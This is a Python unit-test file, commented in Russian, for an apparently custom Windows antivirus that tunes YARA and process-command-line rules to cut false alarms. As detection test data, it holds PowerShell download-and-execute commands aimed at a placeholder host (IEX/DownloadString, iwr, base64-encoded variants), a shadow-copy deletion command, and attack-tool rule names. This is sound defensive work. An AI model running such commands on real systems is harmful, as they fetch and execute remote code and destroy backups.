"""Ложные тревоги с настоящих машин (журналы службы двух машин, 03–07.12.2026).

1. Плагин установщиков NSIS (`ns*.tmp\\UAC.dll`) совпадал с правилом-признаком YARA «…INDICATOR_TOOL_UAC_NSISUAC» и
   получал уровень «угроза»: правило узнаёт инструмент, а не вредоносное семейство.
2. Поиск по коду (`rg.exe` со словами IEX, DownloadString, FromBase64String в шаблоне) получал уровень «угроза»:
   правила текста скрипта применялись к командной строке любой программы, а не только интерпретатора.
"""
import tests  # noqa: F401  обвязка: папка данных — временная (A13)
import base64
import unittest

from aiav.core import rules, scan, winevents


def run_event(exe, cmd):
    return ("2026-12-07 12:00:00", {"NewProcessName": exe, "CommandLine": cmd, "ParentProcessName": "C:\\x\\parent.exe"})


def enc(script):
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


class YaraIndicatorTests(unittest.TestCase):
    STRONG = "YARA: DITEKSHEN_INDICATOR_TOOL_UAC_NSISUAC" + scan.YARA_STRONG

    def test_tool_indicator_on_unsigned_file_is_suspicion_not_threat(self):
        w, text = scan.soften_yara(6, self.STRONG, {"signed": False})
        self.assertEqual(w, 3)
        self.assertIn("DITEKSHEN_INDICATOR_TOOL_UAC_NSISUAC", text)
        # вместе с «нет подписи» и «временная папка» это 5: подозрительно, но не угроза
        self.assertEqual(scan._level(w + 1 + 1), "suspicious")

    def test_family_rule_on_unsigned_file_keeps_full_weight(self):
        self.assertEqual(scan.soften_yara(6, "YARA: MALPEDIA_Win_Emotet" + scan.YARA_STRONG, {"signed": False})[0], 6)
        self.assertEqual(scan.soften_yara(6, "YARA: MALPEDIA_Win_Emotet" + scan.YARA_STRONG, None)[0], 6)

    def test_attack_tool_rule_on_unsigned_file_stays_threat(self):
        """Смягчается только названная деталь установщика: остальные правила «…_TOOL_…» узнают инструменты нападения."""
        for rule in ("DITEKSHEN_INDICATOR_TOOL_PWS_Mimikatz", "DITEKSHEN_INDICATOR_TOOL_Sliver",
                     "SEKOIA_Tool_Chisel_Strings", "DITEKSHEN_INDICATOR_TOOL_EXP_Eternalblue"):
            text = "YARA: " + rule + scan.YARA_STRONG
            self.assertEqual(scan.soften_yara(6, text, {"signed": False}), (6, text), rule)

    def test_weak_indicator_is_not_raised(self):
        self.assertEqual(scan.soften_yara(1, "YARA: SOME_SUSP_Thing", {"signed": False})[0], 1)


class ProcessCommandLineTests(unittest.TestCase):
    SEARCH = 'C:/Users/u/.tool/bin/rg.exe --hidden -n -e "IEX|DownloadString|FromBase64String" C:/dev/project'

    def rows(self, exe, cmd):
        return winevents.score_process_events([run_event(exe, cmd)])

    def test_search_tool_with_script_words_is_not_a_finding(self):
        self.assertEqual(self.rows("C:\\Users\\u\\.tool\\bin\\rg.exe", self.SEARCH), [])

    def test_undecodable_e_option_of_other_program_is_not_encoded_powershell(self):
        cmd = "C:\\tools\\rg.exe -e abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ012345 C:\\dev"
        self.assertEqual(self.rows("C:\\tools\\rg.exe", cmd), [])

    def test_powershell_with_the_same_words_is_a_finding(self):
        cmd = "powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\""
        rows = self.rows("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", cmd)
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]["level"], "threat")

    def test_cmd_carrier_is_a_finding(self):
        cmd = "cmd.exe /c powershell -w hidden -c \"iex (iwr http://x/a)\""
        self.assertEqual(len(self.rows("C:\\Windows\\System32\\cmd.exe", cmd)), 1)

    def test_renamed_powershell_with_encoded_command_is_still_a_finding(self):
        script = "IEX (New-Object Net.WebClient).DownloadString('http://x/a'); [Convert]::FromBase64String('AAAA')"
        cmd = "C:\\Users\\u\\AppData\\Roaming\\svc.exe -enc " + enc(script)
        rows = self.rows("C:\\Users\\u\\AppData\\Roaming\\svc.exe", cmd)
        self.assertEqual(len(rows), 1)
        self.assertIn("закодированная команда PowerShell (раскодирована)", rows[0]["reasons"])
        self.assertIn("загрузка из сети", rows[0]["reasons"])

    def test_renamed_powershell_with_launch_flags_is_still_a_finding(self):
        """Копия powershell.exe под чужим именем без -enc: её выдают ключи запуска."""
        exe = "C:\\Users\\u\\AppData\\Roaming\\svc.exe"
        cmd = exe + " -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\""
        rows = self.rows(exe, cmd)
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]["level"], "threat")

    def test_search_tool_hidden_option_is_not_a_powershell_flag(self):
        self.assertEqual(rules.process_rules("C:\\tools\\rg.exe", self.SEARCH), ([], ""))
        self.assertEqual(rules.process_rules("C:\\tools\\grep.exe", "grep -n --no-messages -e \"iex\" C:\\dev"), ([], ""))

    def test_process_snapshot_judges_command_line_the_same_way(self):
        """Снимок запущенных программ (core/processes) не считает находкой поиск по коду."""
        from types import SimpleNamespace
        from unittest.mock import patch
        import psutil
        from aiav.core import processes, signature

        def proc(pid, exe, cmd):
            return SimpleNamespace(info={"pid": pid, "name": exe.rsplit("\\", 1)[-1], "exe": exe, "cmdline": cmd})

        ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
        found = [proc(11, "C:\\tools\\rg.exe", ["rg.exe", "-n", "-e", "IEX|DownloadString|FromBase64String", "C:\\dev"]),
                 proc(12, ps, ["powershell", "-w", "hidden", "-c", "IEX (New-Object Net.WebClient).DownloadString('http://x/a')"])]
        with patch.object(psutil, "net_connections", return_value=[]), \
                patch.object(psutil, "process_iter", return_value=found), \
                patch.object(signature, "signed_cached", return_value=True):
            rows = {r["pid"]: r for r in processes.collect_processes()}
        self.assertEqual((rows[11]["score"], rows[11]["level"]), (0, "clean"))
        self.assertEqual(rows[12]["level"], "threat")

    def test_system_tool_rules_still_work(self):
        rows = self.rows("C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet")
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]["level"], "threat")

    def test_launch_from_temp_still_counts_for_any_program(self):
        exe = "C:\\Users\\u\\AppData\\Local\\Temp\\x.exe"
        rows = self.rows(exe, exe + " -enc " + enc("Start-Sleep 1; Write-Host 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaa'"))
        self.assertEqual(len(rows), 1)
        self.assertIn("запуск из временной папки", rows[0]["reasons"])


if __name__ == "__main__":
    unittest.main()
